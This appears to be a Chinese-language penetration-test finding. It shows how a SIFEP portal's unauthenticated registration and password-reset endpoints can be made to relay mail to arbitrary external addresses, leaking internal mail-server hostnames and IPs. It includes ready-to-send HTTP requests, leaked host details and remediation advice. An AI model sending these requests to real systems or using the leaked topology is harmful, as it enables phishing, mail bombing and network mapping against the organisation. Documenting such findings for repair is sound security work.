# SIFEP 门户 esqueciSenha 匿名外部邮箱中继 + 内部邮件拓扑泄露

## 结论（一句话）

SIFEP 门户的 `/sifep-portal/ws/loginPortal/cadastrar` 与 `/esqueciSenha` 均在鉴权白名单外
（只需前端硬编码的 `authCode: 4`）。服务端**不校验邮箱域名归属**，任意外部域名邮箱可注册；
随后匿名调用 `esqueciSenha`，应用后端**经组织内部 Postfix 中继向该外部地址真实投递**，
邮件 `Received` 链把内部邮件服务器 FQDN、公网出口 IP 和私网 IP 全部带出。

**边界（必须写进报告）**：重置邮件正文是空模板，只回显收件地址，**不含新口令**；
用完整邮箱 / 邮箱前缀 / 注册时原口令登录均返回 `Usuario ou senha inválidos`。
因此本条是「匿名发信能力 + 内部邮件拓扑泄露」，**不是**账号接管。

## 前置条件

- SIFEP 门户 443 公网可达；环境子域形如 `<env>.cedesrj.mobilidade.<org>`（des/hml/prd）。
- 零账号、零会话、零 Cookie、零 Authorization。
- **必须** `curl --noproxy '*'` 或原生 socket+TLS 直连源站；走 mitmproxy/httpx/系统代理
  会拿到 403/502 或假 200，这是本类目标最常见误报源。
- 一个可收信的外部邮箱（实测用 api.mail.tm 系列临时邮箱，便于拉原始 `.eml`）。
- 注册所需的校验位正确 CPF（11 位，mod-11 现生成）+ CNPJ（如 `99999999000191`）。

## 1) 用任意外部域名邮箱匿名注册

```http
POST /sifep-portal/ws/loginPortal/cadastrar HTTP/1.1
Host: <SIFEP_HOST>
authCode: 4
Content-Type: application/json
Content-Length: <n>
Connection: close

{"email":"<外部可收信邮箱>",
 "nomecompleto":"QA",
 "senha":"<自选口令>",
 "confirmasenha":"<自选口令>",
 "cpf":"<11位有效CPF>",
 "tipoUsuarioId":3,
 "cnpj":"99999999000191",
 "telefoneFixo":"1133334444",
 "telefoneCelular":"11987654321",
 "ufId":26,
 "municipioId":1,
 "orgaoId":1,
 "abrangenciaIdFake":"SM",
 "abrangenciaId":1}
```

```http
HTTP/1.1 200
{"temErro":false,"msgsErro":["Leitura feita com sucesso."]}
```

判据：200 + `Leitura feita com sucesso.` = 外部域名被接受（无域名白名单、无邮箱验证码）。
反证：空 body 或只给 `{"email":...}` → `{"temErro":true,"msgsErro":["Erro ao Cadastrar Usuario"]}`，
说明不是静态桩。

> 账号是否真入库、`icAtivo=0` 审批门槛等细节见同平台条目
> `sifep-portal-ws-loginportal-cadastrar-anon-self-register`（本条的注册步与该条一致，可交叉复用）。

## 2) 匿名触发找回密码（本条核心）

```http
POST /sifep-portal/ws/loginPortal/esqueciSenha HTTP/1.1
Host: <SIFEP_HOST>
authCode: 4
Content-Type: application/json
Content-Length: <n>
Connection: close

{"email":"<上一步的外部邮箱>","conteudo":"<上一步的外部邮箱>"}
```

```http
HTTP/1.1 200
{"temErro":false,"msgsErro":["Nova senha enviada por email."]}
```

注意：**接口回显"已发信"不等于成立**，必须做第 3 步收信取证。

## 3) 收信取证（判据所在）

用临时邮箱 API 拉原始 `.eml`，核对三件事：

```text
Received: from pushapl16.aplicacao.caixa.gov.br (pushapl16.aplicacao.caixa.gov.br [200.201.163.66])
          by in.mail.tm ...
Received: from dge7260ux0031.localdomain (DGE7260UX0031.intra.<org> [10.216.76.31])
          by pushapl16.aplicacao.caixa.gov.br (Postfix) ...
Received: from srjdeapllx156.host.trj (localhost.localdomain [127.0.0.1])
          by srjdeapllx156.localdomain (Postfix) ...
From: sifep@<org>
Subject: SIFEP - Reset de senha
```

| 观察点 | 本次实测 | 说明 |
|---|---|---|
| 收件人 | 任意外部域名邮箱 | 无域名白名单 |
| 发件人 | 业务域地址（sifep@…） | 品牌发信滥用面（材料未记录 SPF/DKIM 结果，勿假设通过校验） |
| 中继链 | 公网出口 + intra 域 FQDN + 私网 10.x | 内部邮件拓扑/主机名泄露 |
| 正文 | 仅一行收件地址 | 空模板，**无新口令** |
| 登录 | 全部 `Usuario ou senha inválidos` | 不构成账号接管 |

上表主机名/IP 为本次实测泄露样本；换目标时按同样位置在 `Received` 头里取值。

## 4) 边界与已证否的升级路径

| 尝试 | 结果 | 结论 |
|---|---|---|
| 用重置邮件里的内容登录 | 正文为空，无凭据 | 走不通 |
| 用完整外部邮箱做账号登录 | `Usuario ou senha inválidos` | 走不通 |
| 用邮箱 @ 前缀做账号登录 | `Usuario ou senha inválidos` | 走不通 |
| 用注册时原口令登录 | `Usuario ou senha inválidos` | 账号 `icAtivo=0` 且被重置分支影响 |
| 改 `authCode` 1..10 | 写/发信端点仍可用，读端点 401 | `authCode` 不是边界 |

## 影响面

- 匿名（零凭据）驱动组织内部邮件系统向任意外部地址真实投递，可作为**邮件轰炸 / 品牌钓鱼跳板**
  （发件域为组织自有域，收件人信任度高）。
- 邮件头泄露内部邮件服务器命名规范、内网网段与中继拓扑，为后续内网邮件系统攻击提供测绘输入。
- 不泄露口令、不建立会话，单条定级 low；但与外发频率结合可升级为资源滥用/钓鱼风险。

## 修复建议

- `cadastrar` / `esqueciSenha` 纳入网关鉴权，不要用前端常量 `authCode` 当边界；
- 邮箱域名白名单 + 邮箱所有权验证（一次性 token）+ 图形/行为验证码 + 按 IP/邮箱/税号限速；
- 重置邮件改为一次性带签名的重置链接，正文不回显提交的邮箱原始串；
- 出站 MTA 剥离内部 `Received` 头（`header_checks`/`smtp_header_checks`），并统一使用带 SPF/DKIM 的专用发信子域。

## 交叉引用

- `sifep-portal-ws-loginportal-cadastrar-anon-self-register`：同一 `cadastrar` 写面，含 CPF/CNPJ 生成脚本与 `icAtivo=0` 审批门槛。
- `sifep-门户-sifep-portal-ws-loginportal-login-jackson-未捕获异常原文回`：同 `loginPortal` 的异常回显面。
- `sifep-portal-ws-generic-unauth-write-faleconosco-doc-cnpj-en`：同平台 `/ws/generic/*` 的匿名发信与写面。